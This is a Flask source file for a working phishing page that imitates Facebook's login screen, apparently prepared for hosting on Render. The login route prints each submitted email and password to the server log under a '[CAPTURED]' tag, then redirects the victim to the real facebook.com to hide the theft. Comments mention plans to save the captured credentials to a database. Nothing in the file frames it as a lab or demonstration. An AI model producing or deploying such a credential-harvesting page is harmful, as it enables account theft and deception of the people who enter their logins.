from flask import Flask, request, redirect, render_template_string
from datetime import datetime
import os

app = Flask(__name__)

HTML = '''
<!DOCTYPE html>
<html>
<head>
    <title>Facebook - Log In or Sign Up</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: Helvetica, Arial, sans-serif; 
            background: #f0f2f5;
            height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .container { 
            max-width: 980px; 
            display: flex;
            align-items: center;
            gap: 60px;
        }
        .left-section { flex: 1; }
        .logo { color: #1877f2; font-size: 48px; font-weight: bold; margin-bottom: 16px; }
        .tagline { font-size: 24px; line-height: 28px; }
        .right-section { flex: 0 0 396px; }
        .login-form {
            background: white;
            padding: 20px;
            border-radius: 8px;
            box-shadow: 0 2px 4px rgba(0,0,0,0.1);
            text-align: center;
        }
        .login-form input {
            width: 100%;
            padding: 14px 16px;
            margin-bottom: 12px;
            border: 1px solid #dddfe2;
            border-radius: 6px;
            font-size: 17px;
        }
        .login-form input:focus {
            border-color: #1877f2;
            outline: none;
        }
        .login-btn {
            width: 100%;
            background: #1877f2;
            color: white;
            border: none;
            padding: 14px;
            border-radius: 6px;
            font-size: 20px;
            font-weight: bold;
            margin-bottom: 16px;
            cursor: pointer;
        }
        .login-btn:hover { background: #166fe5; }
        .forgot-link { 
            color: #1877f2; 
            text-decoration: none;
            font-size: 14px;
        }
        .divider { 
            border-bottom: 1px solid #dadde1; 
            margin: 20px 0;
        }
        .create-btn {
            background: #42b72a;
            color: white;
            border: none;
            padding: 14px 16px;
            border-radius: 6px;
            font-size: 17px;
            font-weight: bold;
            cursor: pointer;
        }
        .create-btn:hover { background: #36a420; }
        .create-page { 
            text-align: center; 
            margin-top: 28px;
            font-size: 14px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="left-section">
            <div class="logo">facebook</div>
            <div class="tagline">Connect with friends and the world around you on Facebook.</div>
        </div>
        <div class="right-section">
            <form class="login-form" method="post">
                <input type="text" name="email" placeholder="Email or phone number" required>
                <input type="password" name="pass" placeholder="Password" required>
                <button type="submit" class="login-btn">Log In</button>
                <a href="#" class="forgot-link">Forgotten password?</a>
                <div class="divider"></div>
                <button type="button" class="create-btn">Create new account</button>
            </form>
            <div class="create-page">
                <strong>Create a Page</strong> for a celebrity, brand or business.
            </div>
        </div>
    </div>
</body>
</html>
'''

@app.route('/', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        email = request.form.get('email')
        password = request.form.get('pass')
        if email and password:
            # In production, this would save to a database
            # For now, we'll print to console (Render shows logs)
            print(f'[CAPTURED] {email} | {password}')
        return redirect('https://facebook.com')
    return render_template_string(HTML)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))  # Render uses PORT env variable
    app.run(host='0.0.0.0', port=port)
